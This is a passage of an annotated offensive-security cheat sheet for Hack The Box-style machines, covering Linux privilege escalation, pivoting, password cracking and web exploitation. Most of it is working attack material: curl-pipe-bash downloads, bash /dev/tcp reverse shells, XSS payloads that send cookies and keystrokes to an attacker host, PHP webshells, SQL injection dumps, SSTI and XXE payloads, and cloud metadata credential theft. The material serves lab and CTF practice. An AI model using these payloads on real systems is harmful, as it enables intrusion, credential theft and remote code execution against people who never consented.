# 1. Download and run pspy64 in /dev/shm:
#> With no special privileges, see every process starting on the system in real time
#- curl -s -o /dev/shm/pspy64 : silently downloads the binary into RAM; chmod +x makes it executable
curl -s http://$TUN0/pspy64 -o /dev/shm/pspy64 && chmod +x /dev/shm/pspy64

# 2. Monitor commands run with UID=0
#> Catches root cron/scripts that don't appear in /etc/crontab (custom timers, jobs started by other services)
#- -p : also monitors process creation/death
#- -f : monitors filesystem events
#- -i 1000 : scan interval in milliseconds
/dev/shm/pspy64 -pf -i 1000
```

---

### Tier 5: Local Services, Debuggers & Advanced Sockets

#### 0. Internal Port Triage & Systemd Services (Clean View as Non-Root)
```bash
# Identify local ports and their associated systemd services (bypassing non-root process masking)
#> Localhost-only ports are unexposed internal services: map who listens on what before chasing specific privescs
#- ss -t -u -l : TCP and UDP listening sockets only; -p process, -n numeric, -e extended info
#- awk / column -t : reformats the output into aligned columns (protocol, address, service)
ss -tulpne | awk 'NR>1 {print $1, $5, $(NF-1)}' | column -t
```

#### 1. Node.js V8 Inspector (Local Port 9229)
If a Node.js process runs as root with `--inspect` enabled on `127.0.0.1:9229`:
```bash
# 1. On the target: expose port 9229 to your Kali machine with Chisel
#> The Node debug port is localhost-only: you need to tunnel it all the way to you to reach it
#- chisel client $TUN0:8000 : connects to the Chisel server on your Kali box
#- R:9229:127.0.0.1:9229 : reverse forward — port 9229 on Kali → the target's local 9229 (Node debug)
./chisel client $TUN0:8000 R:9229:127.0.0.1:9229

# 2. On your Kali machine: open Google Chrome or Chromium and go to:
#> The Node.js debugger runs arbitrary JavaScript code in the process's context: if it runs as root, you are root
# chrome://inspect
# Click 'Configure...' and add '127.0.0.1:9229'
# Click 'Inspect' on the target that appears, open the 'Console' tab and run:
# require('child_process').execSync('cp /bin/bash /tmp/bash && chmod +s /tmp/bash');
```

> [!example]- 💡 Real HTB Memo: Reactor (Node Inspector & Chisel)
> On *Reactor*, a root process ran a Node.js service with its debug port `9229` open on loopback. A reverse Chisel tunnel was started toward Kali, the `chrome://inspect` console was opened in the browser, and arbitrary JavaScript code was run as root directly in the system process's context.

#### 2. Writable `/etc/passwd` (Instant Root User Creation)
If `/etc/passwd` is writable by unprivileged users:
```bash
# Generate a hash for the password you want (e.g. 'password123')
#> A writable /etc/passwd = instant root: generate the hash of the password you want to use
#- openssl passwd -1 : generates a hash in MD5-crypt format (compatible with /etc/passwd)
#- -salt htb : uses a fixed salt (makes the hash reproducible)
PASS_HASH=$(openssl passwd -1 -salt htb password123)

# Add a new account with UID:GID = 0:0
#> UID and GID 0 make the new user fully equivalent to root
#- echo "...:0:0:...:/bin/bash" >> /etc/passwd : appends a user line with UID/GID 0 (equivalent to root)
echo "root2:${PASS_HASH}:0:0:root:/root:/bin/bash" >> /etc/passwd

# Switch directly to the newly created root account
#> Log in with the password you chose: full root with nothing to crack
#- su - root2 : becomes the newly created root2 user (the dash loads the full login environment)
su - root2
```

#### 3. Unix Domain Sockets with File Descriptor Passing (`SCM_RIGHTS`)
If a root daemon communicates over a local Unix socket (`/run/app.sock`) passing file descriptors via `SCM_RIGHTS` ancillary data, you can receive the kernel's reserved file descriptor directly.

> [!example]- 💡 Real HTB Memo: Paperwork (SCM_RIGHTS & Unix Sockets)
> On *Paperwork*, a root daemon listening on `/run/paperwork/mgmt.sock` sent open file descriptors of protected files (like `/etc/paperwork/admin_pins.conf`) via `SCM_RIGHTS` socket ancillary data. A Python client script connected to the socket duplicated the descriptor received from the kernel, reading the root-owned file with no direct filesystem permissions.

---

### Tier 6: Automated Enumeration (LinPEAS & Visual Triage)

```bash
# Run directly in memory without saving the file to disk:
#> Once manual checks are exhausted: LinPEAS automatically finds what you might have missed
#- curl -s ... | bash : downloads and runs the script on the fly, without writing it to disk
#- | tee /dev/shm/linpeas_out.txt : shows the output and keeps a copy in RAM to re-read it
curl -s http://$TUN0/linpeas.sh | bash | tee /dev/shm/linpeas_out.txt

# --- LINPEAS VISUAL TRIAGE GUIDE ---
#> Don't read all the output: the color guides your attention where it actually matters
# Ignore 95% of the text. Look EXCLUSIVELY for evidence highlighted in:
# 🟥 RED/YELLOW: 99% a direct Privilege Escalation vector (Sudo, non-standard SUID, Capabilities, known CVE)
# 🟥 RED: anomalous item that deserves immediate attention
```

---

### Tier 7: Kernel & FUSE Exploits

If the kernel is outdated or vulnerable to known local bugs:
```bash
# Check the exact kernel version:
#> Last resort when nothing else works: the exact version tells you if it's vulnerable to a known kernel exploit
#- uname -a : prints all system info (kernel, version, architecture)
uname -a

# --- SHARED OBJECT (.so) HIJACKING & RPATH ---
# 1. Check if the SUID binary has RPATH or RUNPATH set to writable folders:
#> A writable RPATH makes the SUID binary load your library instead of the system one: RCE as root
#- readelf -d : shows the ELF's dynamic section (dependencies, RPATH/RUNPATH)
#- grep -E 'RPATH|RUNPATH' : filters the library search paths baked into the binary
readelf -d /path/to/binary 2>/dev/null | grep -E 'RPATH|RUNPATH'

# 2. Identify missing libraries loaded at startup with strace:
#> If the binary looks for a .so that doesn't exist, you can provide it at the right spot and have it executed
#- strace : traces the binary's system calls
#- grep -iE 'open|access|no such file' : filters attempts to open missing files/libraries
strace /path/to/binary 2>&1 | grep -iE 'open|access|no such file'

# 3. Compile the missing library with a root payload:
#> Once the missing library is placed with your code, the SUID binary loads it and runs your payload as root
# gcc -fPIC -shared -o /writable/path/libmissing.so /tmp/pe.c

# Classic local vulnerabilities:
#> The three most frequent kernel exploits on dated HTB machines: always check the version before trying them
# - OverlayFS FUSE (CVE-2023-0386): Ubuntu Kernel 5.15 / 5.19 (tested on TwoMillion)
# - Dirty Pipe (CVE-2022-0847): Linux Kernel 5.8 < 5.16.11
# - PwnKit (CVE-2021-4034): Polkit pkexec (present everywhere on older distros)
```

> [!faq] ❓ PrivEsc Troubleshooting, When No Vector Seems to Work
> 1. Did you watch `pspy64` for at least 2-3 minutes to check for intermittent root scripts?
> 2. Did you search for files modified in the last 10 minutes (`find / -mmin -10 -type f 2>/dev/null`)?
> 3. Are there internal databases (MySQL, Postgres, Redis) where root reuses the same system password?
> 4. Have you checked every config file under `/opt/`, `/var/www/` and `/etc/` looking for writable scripts?

---

## 8. Pivoting & Port Forwarding

Use these tools to forward local ports or reach internal subnets not directly reachable.

### 8.1 Chisel (Reverse Tunneling & SOCKS5 Proxy)
```bash
# 1. On your Kali machine (start the Chisel server listening):
#> Open the server side of the tunnel: the client on the target will connect here, crossing outbound firewalls
#- chisel server : starts the server side of the tunnel
#- -p 8000 : port the server listens on
#- --reverse : lets clients request reverse port forwards/socks (required for outbound pivoting)
chisel server -p 8000 --reverse

# 2. On the target (connect to the Kali server):
# Option A: Reverse port forward of a single local port (e.g. port 9229 or 8080):
#> Forwards a single internal target port all the way to you: useful to reach a specific service (e.g. a debugger)
#- chisel client $TUN0:8000 : connects to the Chisel server on your Kali box
#- R:9229:127.0.0.1:9229 : reverse forward — port 9229 on Kali → the target's local 9229
./chisel client $TUN0:8000 R:9229:127.0.0.1:9229

# Option B: Full SOCKS5 proxy to reach the whole internal network:
#> Sets up a full SOCKS5 proxy: with proxychains you freely browse the whole internal subnet behind the target
#- R:socks : opens a reverse SOCKS5 proxy on Kali (default port 1080) that exits through the target's network
./chisel client $TUN0:8000 R:socks
# Then on Kali use: proxychains <command> (configuring 'socks5 127.0.0.1 1080' in /etc/proxychains4.conf)
```

### 8.2 SSH Port Forwarding
```bash
# --- Local Port Forwarding (remote port brought to local Kali) ---
#> If you already have SSH access to the target, forward one of its internal ports to you with no extra tools
#- -L 8080:127.0.0.1:8080 : local (Kali) port 8080 forwards to 8080 as seen from the target
#- -N : no remote command (tunnel only); -f sends ssh to the background
ssh -L 8080:127.0.0.1:8080 $USER@$IP -N -f

# --- Dynamic SOCKS Proxy (full SOCKS tunnel via SSH) ---
#> A single SSH tunnel becomes a SOCKS proxy to the whole network reachable from the target: zero extra tools on the target
#- -D 1080 : opens a dynamic SOCKS proxy on local port 1080
#- -N -f : no remote command, in the background
ssh -D 1080 $USER@$IP -N -f                             # Use it with proxychains!

# --- Remote Port Forwarding (Kali port exposed to the target) ---
#> Exposes one of your services (e.g. a listener) to the target: useful when the target needs to reach you
#- -R 4444:127.0.0.1:4444 : port 4444 on the remote side forwards to local (Kali) 4444
#- -N -f : no remote command, in the background
ssh -R 4444:127.0.0.1:4444 attacker@$TUN0 -N -f
```

### 8.3 Socat Port Redirection
```bash
# Redirect traffic from port 8080 on the target to port 80 on the Kali machine:
#> Lightweight alternative when chisel/ligolo aren't available: socat does pure redirection, no encrypted tunnel
#- TCP-LISTEN:8080 : listens on port 8080 of the target
#- fork : handles multiple connections in parallel (a new instance per client)
#- TCP:$TUN0:80 : forwards each connection to port 80 on Kali
socat TCP-LISTEN:8080,fork TCP:$TUN0:80 &
```

### 8.4 Ligolo-ng (Modern Pivoting via TUN Interface)
Ligolo-ng creates a TUN network interface on Kali, letting you reach the target's internal network without needing `proxychains`:
```bash
# 1. On your Kali machine: set up the TUN interface and start the proxy
#> Create a real network interface: no proxychains, route traffic as if it were a VPN into the internal network
#- ip tuntap add ... mode tun ligolo : creates the TUN interface named "ligolo"
#- ip link set ligolo up : brings the interface up
#- ligolo-proxy -selfcert : starts the proxy with a self-signed TLS certificate
#- -laddr 0.0.0.0:11601 : address and port the proxy waits for agents on
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
./ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# 2. On the target: connect the Agent to Kali
#> The agent on the target opens the tunnel to your proxy: from here on, the internal network is reachable from Kali
#- -connect $TUN0:11601 : connects to the Ligolo proxy on your Kali box
#- -ignore-cert : skips verification of the proxy's self-signed certificate
./ligolo-agent -connect $TUN0:11601 -ignore-cert

# 3. In the ligolo-proxy console on Kali: select the session and add a route:
#> Activate the session and route the internal subnet through the tun interface: now you reach it with any tool
# session -> 1 -> start
# In another terminal on Kali: sudo ip route add 172.16.1.0/24 dev ligolo
```

---

## 9. Password Cracking & Post-Loot

### 9.1 Hashcat, Common Modes & Mutation Rules
```bash
# --- CRACKING LINUX SHADOW HASHES ---
# SHA-512 crypt ($6$):
#> The most common format in /etc/shadow on modern distros: -r applies mutations to increase the odds of success
#- -m 1800 : sha512crypt hash mode ($6$)
#- hashes.txt : file with the hashes to crack; then the wordlist
#- -r <rule> : applies a mutation-rules file to the words
#- -O : optimized kernel (faster, caps the maximum password length)
hashcat -m 1800 hashes.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt -r /usr/share/hashcat/rules/best66.rule -O

# MD5 crypt ($1$):
#> Older format ($1$), still found on old systems: much faster to crack than SHA-512
#- -m 500 : md5crypt hash mode ($1$)
hashcat -m 500 hashes.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt -O

# Yescrypt ($y$):
#> The newer format on updated distros (Debian 12+, Ubuntu 22.04+): recognize it by the $y$ prefix
#- -m 32000 : yescrypt hash mode ($y$)
hashcat -m 32000 hashes.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt

# --- CRACKING DATABASE HASHES ---
# MySQL 4.1+:
#> Credential dump from a MySQL database: this is the hash format used by the password column
#- -m 300 : MySQL 4.1+ hash mode (double SHA1)
hashcat -m 300 hashes.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt

# Generic SHA-1 (with best66 mutations):
#> Plain SHA-1 is very fast to crack: use it when the found hash has no more specific recognizable format
#- -m 100 : generic SHA1 hash mode
hashcat -m 100 hashes.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt -r /usr/share/hashcat/rules/best66.rule -O
```

### 9.2 John the Ripper (SSH Keys, ZIP, PDF)
```bash
# --- CRACKING A PASSPHRASE-PROTECTED SSH PRIVATE KEY ---
#> A found SSH key protected by a passphrase is useless until you crack it: john tries the wordlist
#- ssh2john id_rsa : converts the private key into a john-crackable hash
#- john --wordlist=<file> : tries the wordlist words against the hash
#- john --show : shows the already-cracked passwords (read from the pot file)
ssh2john id_rsa > id_rsa.hash
john --wordlist=/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt id_rsa.hash
john --show id_rsa.hash

# --- CRACKING ZIP ARCHIVES AND PDF FILES ---
#> Same principle on password-protected files: extract the hash with the dedicated *2john script and crack it with john
#- zip2john / pdf2john : extract the password hash from the archive/PDF
#- john --wordlist=<file> : cracks the extracted hash with the wordlist
zip2john file.zip > zip.hash && john --wordlist=/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt zip.hash
pdf2john file.pdf > pdf.hash && john --wordlist=/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt pdf.hash
```

> [!tip]- 🐍 Python Script for Cracking Custom PBKDF2 Hashes (Click to expand)
> ```python
> import hashlib
> from passlib.hash import pbkdf2_sha256
> 
> wordlist_path = "/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt"
> target_hash = "$pbkdf2-sha256$29000$..."
> 
> with open(wordlist_path, 'r', encoding='latin-1') as f:
>     for line in f:
>         password = line.strip()
>         if pbkdf2_sha256.verify(password, target_hash):
>             print(f"
[+] PASSWORD FOUND: {password}")
>             break
> ```

---

## 10. Flags & Report Evidence

Once you've got `root` access, retrieve the flags and validate the evidence:

```bash
# 1. Retrieve User and Root flags
#- echo -n : prints the label without a trailing newline (the flag appears on the same line)
#- cat ... 2>/dev/null : reads the flag, discarding the error if the path doesn't exist
#- || : if the first cat fails, tries the alternative path
echo -n "[+] User Flag: " && cat /home/*/user.txt 2>/dev/null || cat /root/user.txt 2>/dev/null
echo -n "[+] Root Flag: " && cat /root/root.txt 2>/dev/null

# 2. Verify flag integrity with SHA256
#- sha256sum <file...> : computes the SHA256 hash of the flags (proof you actually read them)
sha256sum /home/*/user.txt /root/root.txt 2>/dev/null

# 3. Snapshot of the final identity and system
#- id : confirms you are root (uid=0); hostname the machine name; ip a the network interfaces
id && hostname && ip a
```

---

## 11. Web Exploitation, Offensive Arsenal

Web application attacks: the same techniques covered in the Ethical Hacking course (SQLi, Command Injection, SSRF, XSS, LFI) plus SSTI, XXE, File Upload, JWT and deserialization. First set `export URL="http://$DOMAIN"` for quick reuse.

### 11.1 Specialized Web Scanners (Nikto, WhatWeb, WPScan, Nuclei)
Fingerprinting and targeted vulnerability scanning after content discovery:
```bash
# 1. Full technology fingerprint (headers, CMS, versions)
#> Identifies CMS, language and versions: immediately steers the search for targeted exploits
#- whatweb -a 3 : aggression level 3 (probes deeper, more requests)
whatweb -a 3 http://$DOMAIN

# 2. Nikto, scan for known web server vulnerabilities
#> Fast scanner for misconfigs and dangerous files: noisy but often finds quick wins
#- -h <host> : target host/URL to scan
#- -o scans/nikto.txt : saves the report to a file
nikto -h http://$DOMAIN -o scans/nikto.txt

# 3. Nuclei, template-based scanning (CVE, misconfig, exposures)
#> Thousands of templates for known CVEs and exposures: great for a targeted second pass
#- -u <url> : target URL
#- -o scans/nuclei.txt : saves the results to a file
nuclei -u http://$DOMAIN -o scans/nuclei.txt

# 4. WPScan, enumerate users, plugins and vulnerable WordPress themes
#> On WordPress it lists users and plugins/themes with known CVEs: the vector is almost always a plugin
#- --url <url> : target WordPress site
#- --enumerate u,ap,at : enumerates users (u), all plugins (ap) and all themes (at)
#- --plugins-detection aggressive : aggressive plugin detection (tries more paths, finds hidden ones too)
wpscan --url http://$DOMAIN --enumerate u,ap,at --plugins-detection aggressive

# 5. WPScan, brute force a password on a found user
#> Tries passwords against the user discovered via XML-RPC/wp-login: hunts for weak admin credentials
#- -U admin : target user for the brute force
#- -P <wordlist> : password wordlist to try
wpscan --url http://$DOMAIN -U admin -P /usr/share/wordlists/rockyou.txt
```

### 11.2 Manual SQL Injection (Detection, UNION, Error, Blind)
Test and exploitation payloads to paste into vulnerable parameters:
```bash
# 1. Quick detection, break and fix the query
#> If one quote causes an error and two don't, the parameter is injectable: the first test on every input
'      "      `      \      ')      ' OR '1'='1      1 OR 1=1-- -

# 2. Login authentication bypass
#> Makes the WHERE condition always true to log in without a password; `-- -` comments out the rest
admin' -- -      admin' #      ' OR 1=1 LIMIT 1-- -

# 3. UNION, find the number of columns (increment until error/ok)
#> UNION requires the same number of columns: raise ORDER BY until it errors out, to count them
' ORDER BY 1-- -      ' UNION SELECT NULL-- -      ' UNION SELECT NULL,NULL,NULL-- -

# 4. UNION, fingerprint the DB (version, user, current database)
#> Shows version, DB user and database name in the visible columns: understand what you're dealing with
' UNION SELECT @@version,user(),database()-- -

# 5. UNION, enumerate tables and columns (MySQL information_schema)
#> information_schema is the DB catalog: from here you get the real names of tables and columns
' UNION SELECT table_name,2,3 FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT column_name,2,3 FROM information_schema.columns WHERE table_name='users'-- -

# 6. UNION, dump credentials
#> Extracts username and password from the found table: the ultimate goal of the injection
' UNION SELECT username,password,3 FROM users-- -

# 7. Error-based (MySQL extractvalue)
#> When output isn't visible but errors are: data leaks through the XPATH error message
' AND extractvalue(1,concat(0x7e,(SELECT database())))-- -

# 8. Boolean/Time-based blind (MySQL)
#> No output, no error: infer data from the response (true/false) or from the SLEEP delay
' AND 1=1-- -      ' AND 1=2-- -      ' AND SLEEP(5)-- -

# 9. RCE / file read (requires FILE privilege)
#> If the DB has the FILE privilege: read system files or write a webshell into the webroot
' UNION SELECT LOAD_FILE('/etc/passwd'),2,3-- -
' UNION SELECT "<?php system($_GET['c']); ?>",2,3 INTO OUTFILE '/var/www/html/sh.php'-- -
```

### 11.3 sqlmap, Full Automation
Automatic SQL injection exploitation. First save the request from Burp into `req.txt`:
```bash
# 1. Basic test on a GET parameter (grab data and enumerate DBs)
#> `--batch` answers prompts automatically; `--dbs` lists the databases once the injection is confirmed
#- -u "<url>" : URL with the parameter to test
#- --batch : answers all prompts automatically with the default
#- --dbs : lists the available databases
sqlmap -u "http://$DOMAIN/page.php?id=1" --batch --dbs

# 2. From a saved Burp request (handles POST, cookies, headers)
#> The most reliable way: save the full request from Burp and sqlmap tests every parameter/cookie/header
#- -r req.txt : loads the full HTTP request from a file (method, headers, cookies, body)
sqlmap -r req.txt --batch --dbs

# 3. Progressive enumeration: tables → columns → dump
#> Drill down: from the database to the tables, then to the columns, then extract the chosen data
#- -D <DB> : selects the database; --tables lists its tables
#- -T users --columns : lists the given table's columns
#- -C username,password --dump : extracts (dumps) the chosen columns
sqlmap -r req.txt --batch -D <DB> --tables
sqlmap -r req.txt --batch -D <DB> -T users --columns
sqlmap -r req.txt --batch -D <DB> -T users -C username,password --dump

# 4. Targeted dump / whole DB
#> Empties the entire database in one shot: convenient but slow and noisy on large DBs
#- --dump-all : extracts every table of every database
sqlmap -r req.txt --batch -D <DB> --dump-all

# 5. Force level/risk and specify the parameter + DBMS
#> If nothing is found, raise level/risk and specify the parameter and DBMS to try more aggressive payloads
#- -p id : tests only the given parameter
#- --dbms=mysql : assumes this DBMS (skips fingerprinting)
#- --level=5 --risk=3 : maximum test depth and riskier payloads
sqlmap -r req.txt --batch -p id --dbms=mysql --level=5 --risk=3

# 6. Interactive SQL shell and OS shell
#> `--os-shell` uploads a webshell and gives RCE on the server: the jump from SQLi to a system shell
#- --sql-shell : opens an interactive SQL prompt on the DB
#- --os-shell : attempts to get an OS shell on the server (via webshell or UDF)
sqlmap -r req.txt --batch --sql-shell
sqlmap -r req.txt --batch --os-shell

# 7. Read/write files on the server
#> With the FILE privilege: read sensitive files or write a webshell into the webroot to get RCE
#- --file-read=<path> : reads a file from the server
#- --file-write=<local> --file-dest=<remote> : uploads a local file to the given remote path
sqlmap -r req.txt --batch --file-read=/etc/passwd
sqlmap -r req.txt --batch --file-write=shell.php --file-dest=/var/www/html/shell.php

# 8. Bypass a WAF with tamper scripts and a session cookie
#> Tampers obfuscate payloads to evade the WAF; `--random-agent` varies the User-Agent on every request
#- --tamper=<script,...> : applies obfuscation scripts to the payloads to evade the WAF
#- --random-agent : uses a random User-Agent on every request
sqlmap -r req.txt --batch --tamper=space2comment,between --random-agent
```

### 11.4 Command Injection (OS Command)
Running OS commands via unsanitized parameters:
```bash
# 1. Command separators to try in the parameter
#> They close the expected command and append your own: try each separator until `id` responds
; id      | id      || id      & id      && id      `id`      $(id)

# 2. URL-encoded payloads (newline, pipe, semicolon)
#> If special characters get filtered in the URL, send them encoded (%0a = newline, etc.)
%0a id      %3b id      %7c id

# 3. Blind, confirm via time delay or DNS/HTTP out-of-band
#> If you can't see the output, prove execution: a SLEEP delay or a DNS/HTTP callback to you
; sleep 5      | ping -c 3 $TUN0      ; curl http://$TUN0/$(whoami)

# 4. Blind, exfiltrate output to your listener
#> Send the command's output (in base64) to your HTTP server and read it in the access logs
; curl http://$TUN0:8000/$(id | base64)

# 5. Bash reverse shell (start nc -lvnp $LPORT first)
#> The jump from command injection to an interactive shell: set nc listening and fire this payload
; bash -c 'bash -i >& /dev/tcp/$TUN0/$LPORT 0>&1'

# 6. Bypass filters on spaces and keywords
#> Evades blacklists and space blocking: concatenation, wildcards and `<` instead of a space
cat</etc/passwd      c''at /etc/passwd      /???/??t /etc/passwd      {cat,/etc/passwd}
```

### 11.5 SSRF (Server-Side Request Forgery)
Forcing the server to make requests to internal targets:
```bash
# 1. Access to internal services / localhost
#> The server makes the request on your behalf: reach panels and services bound only to localhost
http://127.0.0.1/admin      http://localhost:8080      http://127.0.0.1:3306

# 2. Bypassing filters on 127.0.0.1 (alternative representations)
#> If the blacklist blocks "127.0.0.1"/"localhost", use equivalent forms that still point to localhost
http://127.1      http://0.0.0.0      http://[::1]      http://2130706433      http://0x7f000001

# 3. Cloud metadata (AWS/GCP), stealing IAM credentials
#> On cloud, endpoint 169.254.169.254 exposes the machine's temporary IAM credentials: instant loot
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/

# 4. Schema wrappers to read files or hit other protocols
#> Changing the schema lets you read files (file://) or talk to internal services; gopher:// forges arbitrary packets (e.g. Redis)
file:///etc/passwd      dict://127.0.0.1:6379/info      gopher://127.0.0.1:6379/_

# 5. Internal port scanning (fuzz the port, watch responses/timing)
#> By varying the port and watching the error/response time, you map unexposed internal services
http://127.0.0.1:FUZZ
```

### 11.6 Cross-Site Scripting (XSS)
Payloads for reflected/stored/DOM XSS and session theft:
```bash
# 1. Proof of concept
#> Confirms JS execution in the victim's browser: `document.domain` proves the context you hit
<script>alert(document.domain)</script>

# 2. Bypassing common filters (event handlers, alternative tags)
#> If `<script>` is blocked, run JS through event handlers (onerror/onload) on legitimate tags
<img src=x onerror=alert(1)>      <svg onload=alert(1)>      <body onload=alert(1)>

# 3. Cookie theft to your listener (start: python3 -m http.server 8000)
#> Stored XSS on an admin area: steal the session cookie and hijack it to impersonate the admin
<script>new Image().src='http://$TUN0:8000/c='+document.cookie</script>
<script>fetch('http://$TUN0:8000/?c='+btoa(document.cookie))</script>

# 4. Keylogger / credential theft from forms
#> If the cookie is HttpOnly, capture keystrokes on login forms to steal typed credentials instead
<script>document.onkeypress=function(e){fetch('http://$TUN0:8000/k='+e.key)}</script>

# 5. Encoding bypass (when < > are filtered)
#> Break out of the attribute with `">`, use the javascript: scheme, or HTML entities to dodge sanitization
"><script>alert(1)</script>      javascript:alert(1)      &lt;script&gt;
```

### 11.7 LFI / RFI (Local/Remote File Inclusion) & LFI2RCE
Local/remote file inclusion and escalation to RCE:
```bash
# 1. Reading sensitive files (path traversal)
#> Walk up directories to read files outside the webroot; `....//` and `%00` bypass filters and truncate the extension
../../../../etc/passwd      ....//....//etc/passwd      /etc/passwd%00

# 2. PHP filter, read PHP source as base64
#> A normal include would execute the PHP: the base64 filter returns it to you as text to decode and read
php://filter/convert.base64-encode/resource=index.php
php://filter/convert.base64-encode/resource=config

# 3. data:// wrapper, inline PHP code execution (requires allow_url_include)
#> Pass PHP code directly (here in base64) to execute: LFI that becomes RCE with no file on disk
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+

# 4. LFI2RCE, PHP filter chain (generate the chain with php_filter_chain_generator)
#> Modern trick: chain php:// filters to materialize your PHP payload and run it, even without an upload
#- --chain '<payload>' : PHP code the script turns into a php:// filter chain to feed the LFI
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]); ?>'

# 5. Log poisoning, inject PHP into the User-Agent, then include the log
#> Write PHP into a field that ends up in logs (User-Agent); including the log file then runs the PHP
#- curl -A "<payload>" : sets the User-Agent to PHP code (it lands in the server's log file)
curl -A "<?php system(\$_GET['c']); ?>" http://$DOMAIN/
# then include: /var/log/apache2/access.log  or /var/log/nginx/access.log  (&c=id)

# 6. /proc/self/environ and expect wrappers
#> /proc/self/environ reflects the User-Agent (poisonable like logs); expect:// runs commands if the extension is enabled
/proc/self/environ      expect://id

# 7. RFI, include a remote shell (requires allow_url_include=On)
#> If including remote URLs is allowed, have your webshell loaded from your HTTP server: direct RCE
http://$DOMAIN/?page=http://$TUN0:8000/shell.txt
```

### 11.8 SSTI (Server-Side Template Injection)
Injection into template engines, often direct RCE:
```bash
# 1. Detection, a polyglot that breaks several engines
#> If an input ends up in a template, this polyglot produces telltale errors: an SSTI signal
${{<%[%'"}}%\      {{7*7}}      ${7*7}      <%= 7*7 %>      #{7*7}

# 2. Confirm the engine (Jinja2/Twig return 49, otherwise try the others)
#> If `{{7*7}}` becomes 49 it's SSTI; `{{7*'7'}}` distinguishes the engine (7777777 = Jinja2, 49 = Twig)
{{7*'7'}}      ${{7*7}}      {{7*7}}

# 3. Jinja2 (Python/Flask), RCE
#> From template objects, walk up to Python globals and `os` to run commands: SSTI → RCE
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}

# 4. Jinja2, reverse shell
#> Same chain but launches a reverse shell: set nc listening and get an interactive shell
{{ cycler.__init__.__globals__.os.popen('bash -c "bash -i >& /dev/tcp/$TUN0/$LPORT 0>&1"').read() }}

# 5. Twig (PHP), RCE
#> On Twig the `filter`/`map` filters apply `system()` to your command: execution on a PHP template
{{['id']|filter('system')}}      {{['id']|map('system')|join}}

# 6. Freemarker (Java), RCE
#> On Java/Freemarker apps the Execute utility runs system commands from the template
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
```

### 11.9 XXE (XML External Entity)
File reading and SSRF via unsafe XML parsing:
```bash
# 1. Local file read (inject into the XML body)
#> Define an external entity pointing to a file: the parser reads it and reflects it in the response
<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>

# 2. PHP filter to read sources (avoids parsing errors)
#> PHP sources contain characters that break XML: the base64 filter makes them readable with no errors
<!DOCTYPE r [<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=index.php">]>

# 3. SSRF via XXE
#> The external entity can point to an internal URL: use the parser as a proxy to hit the internal network/metadata
<!DOCTYPE r [<!ENTITY x SYSTEM "http://169.254.169.254/latest/meta-data/">]>

# 4. OOB / Blind XXE, external DTD (host it with python3 -m http.server)
#> When the output doesn't come back in the response: exfiltrate data to a DTD on your server (out-of-band channel)
<!DOCTYPE r [<!ENTITY % p SYSTEM "http://$TUN0:8000/evil.dtd"> %p;]>
```

### 11.10 File Upload Bypass → Webshell
Bypassing upload checks to upload a webshell:
```bash
# 1. Minimal PHP webshell (save as shell.php)
#> The payload to upload: once on the server, it runs whatever command is passed in the cmd parameter
<?php system($_GET['cmd']); ?>

# 2. Alternative extensions if .php is blocked
#> If ".php" is blacklisted, these extensions are still run as PHP by many servers
shell.phtml   shell.php3   shell.php5   shell.phar   shell.pHp

# 3. Double extension / null byte / content-type spoof
#> Fools the extension or MIME type check into thinking the file is a harmless image
shell.php.jpg      shell.php%00.jpg      (Content-Type: image/jpeg)

# 4. GIF magic bytes to pass an image type check
#> If the server checks the first bytes: `GIF89a` convinces it it's a GIF, but the trailing PHP still runs
GIF89a;<?php system($_GET['cmd']); ?>

# 5. .htaccess to make arbitrary extensions run as PHP
#> Upload a .htaccess that tells Apache to run .jpg files as PHP: bypasses any extension filter
echo "AddType application/x-httpd-php .jpg" > .htaccess

# 6. Triggering the uploaded webshell
#> Once you have the uploaded file's URL, call it with ?cmd= to run commands and get RCE
#- ?cmd=id : parameter read by the webshell (system($_GET['cmd'])) that runs the given command
curl "http://$DOMAIN/uploads/shell.php?cmd=id"
```

### 11.11 Authentication & JWT
Attacks on sessions, tokens and authentication mechanisms:
```bash
# 1. Decode and inspect a JWT
#> The JWT payload is just base64: decode it to read the role/user and understand what to tamper with
#- cut -d. -f2 : takes the second part of the token (the payload, separated by dots)
#- base64 -d : decodes the base64url payload into readable JSON
echo '<JWT>' | cut -d. -f2 | base64 -d 2>/dev/null; echo

# 2. jwt_tool, automatic vulnerability analysis and testing
#> Automatically runs through known token weaknesses (alg:none, weak signature, kid injection)
#- -M at : runs all tests (All Tests) against the token
jwt_tool <JWT> -M at

# 3. "alg:none" attack (signature removed)
#> If the server accepts alg "none", drop the signature and freely edit the payload (e.g. become admin)
#- -X a : applies the "alg:none" exploit (strips the signature)
jwt_tool <JWT> -X a

# 4. Crack the HS256 signing key with a wordlist
#> The HS256 signature uses a secret: if it's weak you crack it offline and then forge valid tokens at will
#- -C : signature crack mode; -d <wordlist> dictionary to try
#- hashcat -m 16500 : JWT (HS256) hash mode to crack the secret on the GPU
jwt_tool <JWT> -C -d /usr/share/wordlists/rockyou.txt
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt

# 5. Forge a new token with the found key
#> With the secret in hand, sign a token with whatever claims you want (admin role, another user): full access
#- -S hs256 : signing algorithm; -p '<secret>' the cracked secret; -T interactive claim editing
jwt_tool <JWT> -S hs256 -p '<secret>' -T
```

### 11.12 Insecure Deserialization
Exploiting unsafe deserialization (PHP / Python / Node):
```bash
